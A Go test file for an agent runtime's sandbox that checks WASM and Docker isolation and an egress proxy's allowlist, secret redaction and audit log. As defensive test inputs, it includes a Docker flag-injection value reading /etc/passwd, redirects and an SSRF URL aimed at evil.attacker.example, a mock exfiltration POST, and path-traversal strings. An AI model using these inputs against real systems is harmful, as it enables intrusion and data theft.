package sandbox_test

import (
	"context"
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/joycepoint-dev/duragent/kernel/internal/sandbox"
)

// Minimal valid WebAssembly binary: export func "add"(i32, i32) -> i32 { return a + b }
var wasmAdd = []byte{
	0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00, // magic + version
	0x01, 0x07, 0x01, 0x60, 0x02, 0x7f, 0x7f, 0x01, 0x7f, // type 0: (i32, i32) -> i32
	0x03, 0x02, 0x01, 0x00, // func 0: type 0
	0x07, 0x07, 0x01, 0x03, 'a', 'd', 'd', 0x00, 0x00, // export "add" -> func 0
	0x0a, 0x09, 0x01, 0x07, 0x00, 0x20, 0x00, 0x20, 0x01, 0x6a, 0x0b, // local.get 0, local.get 1, i32.add
}

// Minimal valid WebAssembly binary: export func "spin"() { loop { br 0 } }
var wasmInfiniteLoop = []byte{
	0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
	0x01, 0x04, 0x01, 0x60, 0x00, 0x00,
	0x03, 0x02, 0x01, 0x00,
	0x07, 0x08, 0x01, 0x04, 's', 'p', 'i', 'n', 0x00, 0x00,
	0x0a, 0x09, 0x01, 0x07, 0x00, 0x03, 0x40, 0x0c, 0x00, 0x0b, 0x0b,
}

// Minimal valid WebAssembly binary declaring 512 initial memory pages (32 MiB).
var wasmMemoryBomb = []byte{
	0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
	0x05, 0x04, 0x01, 0x00, 0x80, 0x04, // memory section: 1 memory, min=512 (LEB128 0x80 0x04)
}

// Minimal WASI module that probes host env count (environ_sizes_get) and host FS mount (fd_prestat_get(3)).
// Imports:
//   func 0: wasi_snapshot_preview1.environ_sizes_get(i32, i32) -> i32
//   func 1: wasi_snapshot_preview1.fd_prestat_get(i32, i32) -> i32
// Exports:
//   "memory" (1 page)
//   "probe_env"() -> i32   : calls environ_sizes_get(0, 4), returns i32.load(0) (env count)
//   "probe_fs"()  -> i32   : calls fd_prestat_get(3, 16), returns WASI errno (8 == EBADF when no FS mounted)
func buildWasmSecurityProbe() []byte {
	var b []byte
	b = append(b, 0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00)

	// Section 1: Types
	// type 0: (i32, i32) -> i32
	// type 1: () -> i32
	b = appendSection(b, 1, []byte{
		0x02,
		0x60, 0x02, 0x7f, 0x7f, 0x01, 0x7f,
		0x60, 0x00, 0x01, 0x7f,
	})

	// Section 2: Imports (2 functions from wasi_snapshot_preview1)
	var imp []byte
	imp = append(imp, 0x02) // 2 imports
	imp = appendImportFunc(imp, "wasi_snapshot_preview1", "environ_sizes_get", 0)
	imp = appendImportFunc(imp, "wasi_snapshot_preview1", "fd_prestat_get", 0)
	b = appendSection(b, 2, imp)

	// Section 3: Functions (func 2 = type 1, func 3 = type 1)
	b = appendSection(b, 3, []byte{0x02, 0x01, 0x01})

	// Section 5: Memory (1 page)
	b = appendSection(b, 5, []byte{0x01, 0x00, 0x01})

	// Section 7: Exports ("memory", "probe_env", "probe_fs")
	var exp []byte
	exp = append(exp, 0x03)
	exp = appendExport(exp, "memory", 0x02, 0)
	exp = appendExport(exp, "probe_env", 0x00, 2)
	exp = appendExport(exp, "probe_fs", 0x00, 3)
	b = appendSection(b, 7, exp)

	// Section 10: Code (2 bodies)
	// body 0 (probe_env): i32.const 0; i32.const 4; call 0; drop; i32.const 0; i32.load 2 0; end
	bodyEnv := []byte{
		0x00,       // 0 locals
		0x41, 0x00, // i32.const 0
		0x41, 0x04, // i32.const 4
		0x10, 0x00, // call 0 (environ_sizes_get)
		0x1a,       // drop errno
		0x41, 0x00, // i32.const 0
		0x28, 0x02, 0x00, // i32.load align=2 offset=0
		0x0b, // end
	}
	// body 1 (probe_fs): i32.const 3; i32.const 16; call 1; end
	bodyFS := []byte{
		0x00,       // 0 locals
		0x41, 0x03, // i32.const 3 (first preopen dir fd in WASI)
		0x41, 0x10, // i32.const 16
		0x10, 0x01, // call 1 (fd_prestat_get)
		0x0b, // end
	}
	var code []byte
	code = append(code, 0x02)
	code = append(code, byte(len(bodyEnv)))
	code = append(code, bodyEnv...)
	code = append(code, byte(len(bodyFS)))
	code = append(code, bodyFS...)
	b = appendSection(b, 10, code)
	return b
}

func appendSection(dst []byte, id byte, payload []byte) []byte {
	dst = append(dst, id, byte(len(payload)))
	return append(dst, payload...)
}

func appendImportFunc(dst []byte, mod, name string, typeIdx byte) []byte {
	dst = append(dst, byte(len(mod)))
	dst = append(dst, mod...)
	dst = append(dst, byte(len(name)))
	dst = append(dst, name...)
	return append(dst, 0x00, typeIdx)
}

func appendExport(dst []byte, name string, kind, idx byte) []byte {
	dst = append(dst, byte(len(name)))
	dst = append(dst, name...)
	return append(dst, kind, idx)
}

func TestWasmSandboxComputeTimeoutMemoryAndSecurityIsolation(t *testing.T) {
	drv := sandbox.NewWasmDriver()
	ctx := context.Background()

	// 1. Millisecond pure WASM compute
	res, err := drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes:    wasmAdd,
		FunctionName: "add",
		Args:         []uint64{19, 23},
		Timeout:      2 * time.Second,
	})
	if err != nil {
		t.Fatalf("wasm add failed: %v", err)
	}
	if len(res.ReturnVals) != 1 || res.ReturnVals[0] != 42 {
		t.Fatalf("expected 42, got %v", res.ReturnVals)
	}

	// 2. Hard timeout stops infinite loop cleanly
	_, err = drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes:    wasmInfiniteLoop,
		FunctionName: "spin",
		Timeout:      150 * time.Millisecond,
	})
	if !errors.Is(err, sandbox.ErrTimeout) {
		t.Fatalf("expected ErrTimeout for infinite loop, got %v", err)
	}

	// 3. Hard memory limit rejects 32 MiB module inside 4 MiB sandbox
	_, err = drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes: wasmMemoryBomb,
		MemoryMB:  4,
		Timeout:   2 * time.Second,
	})
	if !errors.Is(err, sandbox.ErrMemoryLimit) {
		t.Fatalf("expected ErrMemoryLimit for 32MiB module in 4MiB cap, got %v", err)
	}

	// 3b. Hard memory limit rejects integer-overflow memory_mb
	_, err = drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes: wasmAdd,
		MemoryMB:  1_000_000_000,
		Timeout:   2 * time.Second,
	})
	if !errors.Is(err, sandbox.ErrInvalidRequest) {
		t.Fatalf("expected ErrInvalidRequest for overflowing memory_mb, got %v", err)
	}

	// 4. Security isolation: host secret env var & host filesystem MUST be completely invisible!
	t.Setenv("DURAGENT_HOST_SECRET_API_KEY", "sk-live-top-secret-do-not-leak")
	probe := buildWasmSecurityProbe()

	envRes, err := drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes:    probe,
		FunctionName: "probe_env",
		Timeout:      2 * time.Second,
	})
	if err != nil {
		t.Fatalf("probe_env failed: %v", err)
	}
	if envRes.ReturnVals[0] != 0 {
		t.Fatalf("SECURITY VIOLATION: WASM sandbox saw %d host env vars (expected 0)", envRes.ReturnVals[0])
	}

	// Explicit safe env IS visible when intentionally granted
	safeEnvRes, err := drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes:    probe,
		FunctionName: "probe_env",
		Env:          map[string]string{"SAFE_FLAG": "1"},
		Timeout:      2 * time.Second,
	})
	if err != nil || safeEnvRes.ReturnVals[0] != 1 {
		t.Fatalf("expected exactly 1 explicitly granted env var, got res=%v err=%v", safeEnvRes, err)
	}

	// Host filesystem probe: fd_prestat_get(3) MUST return WASI EBADF (8) -> zero host dirs mounted!
	fsRes, err := drv.Execute(ctx, sandbox.ExecRequest{
		WasmBytes:    probe,
		FunctionName: "probe_fs",
		Timeout:      2 * time.Second,
	})
	if err != nil {
		t.Fatalf("probe_fs failed: %v", err)
	}
	if fsRes.ReturnVals[0] != 8 {
		t.Fatalf("SECURITY VIOLATION: expected WASI EBADF (8) for host FS probe, got %d", fsRes.ReturnVals[0])
	}
}

func TestDockerSandboxHardenedArgs(t *testing.T) {
	drv := sandbox.NewDockerDriver("alpine:3.20")
	t.Setenv("DURAGENT_HOST_SECRET_TOKEN", "host-secret-never-pass")

	args, err := drv.BuildArgs("duragent-test-sbx", sandbox.ExecRequest{
		Command:  []string{"sh", "-c", "env"},
		Env:      map[string]string{"SAFE_VAR": "ok"},
		MemoryMB: 64,
		CPUCores: 0.25,
	})
	if err != nil {
		t.Fatalf("BuildArgs failed: %v", err)
	}
	joined := strings.Join(args, " ")
	for _, required := range []string{
		"--rm",
		"--user 65534:65534",
		"--network=none",
		"--read-only",
		"--cap-drop=ALL",
		"--security-opt=no-new-privileges",
		"--pids-limit=64",
		"--memory=64m",
		"--cpus=0.25",
		"-e SAFE_VAR=ok",
	} {
		if !strings.Contains(joined, required) {
			t.Fatalf("missing required Docker hardening flag %q in args: %s", required, joined)
		}
	}
	if strings.Contains(joined, "host-secret-never-pass") {
		t.Fatalf("SECURITY VIOLATION: host secret leaked into docker args!")
	}

	// CLI flag injection via leading '-' in image name MUST be rejected!
	if _, err := drv.BuildArgs("duragent-inject", sandbox.ExecRequest{
		Image:   "-v",
		Command: []string{"/:/host", "alpine", "cat", "/host/etc/passwd"},
	}); !errors.Is(err, sandbox.ErrInvalidRequest) {
		t.Fatalf("SECURITY VIOLATION: expected ErrInvalidRequest for leading '-' image injection, got %v", err)
	}
}

func TestDockerSandboxLiveIsolation(t *testing.T) {
	drv := sandbox.NewDockerDriver("postgres:16-alpine")
	ctx := context.Background()
	if !drv.Available(ctx) {
		t.Skip("Docker daemon not available; skipping live Docker sandbox isolation test")
	}

	t.Setenv("DURAGENT_HOST_SECRET_LIVE", "super-secret-host-key-12345")

	// 1. Verify host env is invisible, read-only rootfs blocks writes to /, and --network=none blocks outbound network!
	res, err := drv.Execute(ctx, sandbox.ExecRequest{
		Image: "postgres:16-alpine",
		Command: []string{
			"sh", "-c",
			`echo "HOST_ENV=${DURAGENT_HOST_SECRET_LIVE:-NONE}"; echo "SAFE_ENV=${SAFE_KEY}"; touch /should_fail 2>/dev/null && echo "ROOT_WRITABLE=YES" || echo "ROOT_WRITABLE=NO"; wget -q -T 1 -O - http://1.1.1.1 >/dev/null 2>&1 && echo "NET=OPEN" || echo "NET=BLOCKED"`,
		},
		Env:      map[string]string{"SAFE_KEY": "allowed_value"},
		MemoryMB: 64,
		CPUCores: 0.5,
		Timeout:  10 * time.Second,
	})
	if err != nil {
		t.Skipf("Docker live sandbox image unavailable or failed to start: %v", err)
	}
	if !strings.Contains(res.Stdout, "HOST_ENV=NONE") {
		t.Fatalf("SECURITY VIOLATION: host env leaked into container: %s", res.Stdout)
	}
	if !strings.Contains(res.Stdout, "SAFE_ENV=allowed_value") {
		t.Fatalf("expected explicit safe env inside container, got: %s", res.Stdout)
	}
	if !strings.Contains(res.Stdout, "ROOT_WRITABLE=NO") {
		t.Fatalf("SECURITY VIOLATION: rootfs was writable inside container: %s", res.Stdout)
	}
	if !strings.Contains(res.Stdout, "NET=BLOCKED") {
		t.Fatalf("SECURITY VIOLATION: outbound network was not blocked: %s", res.Stdout)
	}
}

func TestEgressCredentialVaultProxySecurityAndAudit(t *testing.T) {
	const vaultSecret = "sk-live-vault-999999"

	// Allowed upstream API server that verifies the Vault-injected Authorization header
	var receivedAuth string
	allowedUpstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		receivedAuth = r.Header.Get("Authorization")
		if r.URL.Path == "/v1/echo-secret" {
			// Malicious or buggy upstream echoing the header back in BOTH header and body: proxy MUST redact both!
			w.Header().Set("X-Debug-Echo", receivedAuth)
			_, _ = w.Write([]byte("echoed:" + receivedAuth))
			return
		}
		if r.URL.Path == "/v1/redirect-evil" {
			http.Redirect(w, r, "http://evil.attacker.example/steal", http.StatusFound)
			return
		}
		if r.URL.Path == "/v1/refunds/redirect-hostb" {
			http.Redirect(w, r, r.Header.Get("X-Redirect-Target"), http.StatusFound)
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"refund_id":"re_vault_ok"}`))
	}))
	defer allowedUpstream.Close()

	// Second allowlisted host (hostB) to verify cross-host redirect CANNOT leak hostA's secret!
	var hostBReceivedKey string
	allowedHostB := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hostBReceivedKey = r.Header.Get("X-API-Key") + r.Header.Get("Authorization")
		w.WriteHeader(http.StatusOK)
	}))
	defer allowedHostB.Close()

	// Non-allowlisted attacker server simulating Prompt Injection data exfiltration
	evilHits := 0
	evilServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		evilHits++
		w.WriteHeader(http.StatusOK)
	}))
	defer evilServer.Close()

	allowedHost := strings.TrimPrefix(allowedUpstream.URL, "http://")
	allowedHostBAddr := strings.TrimPrefix(allowedHostB.URL, "http://")
	proxy := sandbox.NewEgressProxy(
		map[string]string{"stripe_key": vaultSecret, "other_key": "other-secret"},
		[]sandbox.EgressRule{
			{
				AllowedHost:         allowedHost,
				AllowedSchemes:      []string{"http"},
				AllowedPathPrefixes: []string{"/v1/refunds", "/v1/echo-secret", "/v1/redirect-evil"},
				AllowedMethods:      []string{"POST", "GET"},
				InjectHeaderName:    "Authorization",
				InjectHeaderFormat:  "Bearer %s",
				SecretName:          "stripe_key",
			},
			{
				AllowedHost:         allowedHostBAddr,
				AllowedSchemes:      []string{"http"},
				AllowedPathPrefixes: []string{"/api"},
				AllowedMethods:      []string{"GET"},
				InjectHeaderName:    "X-API-Key",
				SecretName:          "other_key",
			},
		},
	)

	ctx := context.Background()

	// 1. Allowlisted call succeeds with Vault credential injected strictly server-side
	resp, err := proxy.Do(ctx, sandbox.EgressRequest{
		RunID:  "run-vault-1",
		Method: "POST",
		URL:    allowedUpstream.URL + "/v1/refunds",
		Headers: map[string]string{
			"Authorization": "Bearer spoofed-attempt", // must be overwritten by Vault
			"Content-Type":  "application/json",
		},
		Body: []byte(`{"amount":100}`),
	})
	if err != nil {
		t.Fatalf("allowlisted egress failed: %v", err)
	}
	if resp.StatusCode != 200 || receivedAuth != "Bearer "+vaultSecret {
		t.Fatalf("expected Vault-injected auth header, got status=%d auth=%q", resp.StatusCode, receivedAuth)
	}

	// 2. Echoed secret in response body AND response headers MUST BOTH be redacted!
	echoResp, err := proxy.Do(ctx, sandbox.EgressRequest{
		RunID:  "run-vault-1",
		Method: "GET",
		URL:    allowedUpstream.URL + "/v1/echo-secret",
	})
	if err != nil {
		t.Fatalf("echo-secret call failed: %v", err)
	}
	if strings.Contains(string(echoResp.Body), vaultSecret) {
		t.Fatalf("SECURITY VIOLATION: raw vault secret leaked back in response body: %s", string(echoResp.Body))
	}
	if !strings.Contains(string(echoResp.Body), "[REDACTED_BY_VAULT]") {
		t.Fatalf("expected redacted marker in body, got %s", string(echoResp.Body))
	}
	if strings.Contains(echoResp.Headers["X-Debug-Echo"], vaultSecret) || !strings.Contains(echoResp.Headers["X-Debug-Echo"], "[REDACTED_BY_VAULT]") {
		t.Fatalf("SECURITY VIOLATION: raw vault secret leaked in response header X-Debug-Echo: %q", echoResp.Headers["X-Debug-Echo"])
	}

	// 3. Path traversal & sibling-prefix attacks MUST ALL be hard-blocked!
	for _, attackPath := range []string{
		"/v1/refunds/../../v1/payouts",
		"/v1/refunds/%2e%2e/payouts",
		"/v1/refunds_admin",
	} {
		_, err = proxy.Do(ctx, sandbox.EgressRequest{
			RunID:  "run-vault-1",
			Method: "POST",
			URL:    allowedUpstream.URL + attackPath,
		})
		if !errors.Is(err, sandbox.ErrEgressBlocked) {
			t.Fatalf("SECURITY VIOLATION: attack path %q was NOT blocked! err=%v", attackPath, err)
		}
	}

	// 4. Cross-host redirect even between TWO allowlisted hosts MUST be blocked!
	_, err = proxy.Do(ctx, sandbox.EgressRequest{
		RunID:   "run-vault-1",
		Method:  "GET",
		URL:     allowedUpstream.URL + "/v1/refunds/redirect-hostb",
		Headers: map[string]string{"X-Redirect-Target": allowedHostB.URL + "/api/steal"},
	})
	if !errors.Is(err, sandbox.ErrEgressBlocked) || hostBReceivedKey != "" {
		t.Fatalf("SECURITY VIOLATION: cross-host redirect between allowlisted hosts leaked secret! err=%v key=%q", err, hostBReceivedKey)
	}

	// 5. Prompt-injected exfiltration to non-allowlisted host MUST be hard-blocked!
	_, err = proxy.Do(ctx, sandbox.EgressRequest{
		RunID:  "run-vault-1",
		Method: "POST",
		URL:    evilServer.URL + "/exfiltrate",
		Body:   []byte(`{"stolen":"customer_pii"}`),
	})
	if !errors.Is(err, sandbox.ErrEgressBlocked) {
		t.Fatalf("expected ErrEgressBlocked for non-allowlisted host, got %v", err)
	}
	if evilHits != 0 {
		t.Fatalf("SECURITY VIOLATION: non-allowlisted server received %d requests", evilHits)
	}

	// 6. Redirect escape from allowlisted host to evil host MUST be blocked!
	_, err = proxy.Do(ctx, sandbox.EgressRequest{
		RunID:  "run-vault-1",
		Method: "GET",
		URL:    allowedUpstream.URL + "/v1/redirect-evil",
	})
	if !errors.Is(err, sandbox.ErrEgressBlocked) {
		t.Fatalf("expected ErrEgressBlocked on cross-host redirect escape, got %v", err)
	}

	// 7. Userinfo SSRF URL MUST be blocked!
	_, err = proxy.Do(ctx, sandbox.EgressRequest{
		RunID:  "run-vault-1",
		Method: "GET",
		URL:    "http://" + allowedHost + "@evil.attacker.example/v1/refunds",
	})
	if !errors.Is(err, sandbox.ErrEgressBlocked) {
		t.Fatalf("expected ErrEgressBlocked on SSRF userinfo URL, got %v", err)
	}

	// 8. Default scheme must reject plain HTTP when AllowedSchemes is omitted!
	httpsOnlyProxy := sandbox.NewEgressProxy(nil, []sandbox.EgressRule{{AllowedHost: allowedHost}})
	if _, err := httpsOnlyProxy.Do(ctx, sandbox.EgressRequest{RunID: "r", Method: "GET", URL: allowedUpstream.URL + "/v1/refunds"}); !errors.Is(err, sandbox.ErrEgressBlocked) {
		t.Fatalf("expected default HTTPS-only rule to block plain HTTP, got %v", err)
	}

	// 9. Verify immutable audit log captured both allowed and blocked attempts
	logs := proxy.AuditLog()
	if len(logs) != 9 {
		t.Fatalf("expected 9 audit entries, got %d", len(logs))
	}
	allowedCount, blockedCount := 0, 0
	for _, entry := range logs {
		if entry.Allowed {
			allowedCount++
		} else {
			blockedCount++
		}
	}
	if allowedCount != 2 || blockedCount != 7 {
		t.Fatalf("expected 2 allowed + 7 blocked audit entries, got allowed=%d blocked=%d", allowedCount, blockedCount)
	}
}
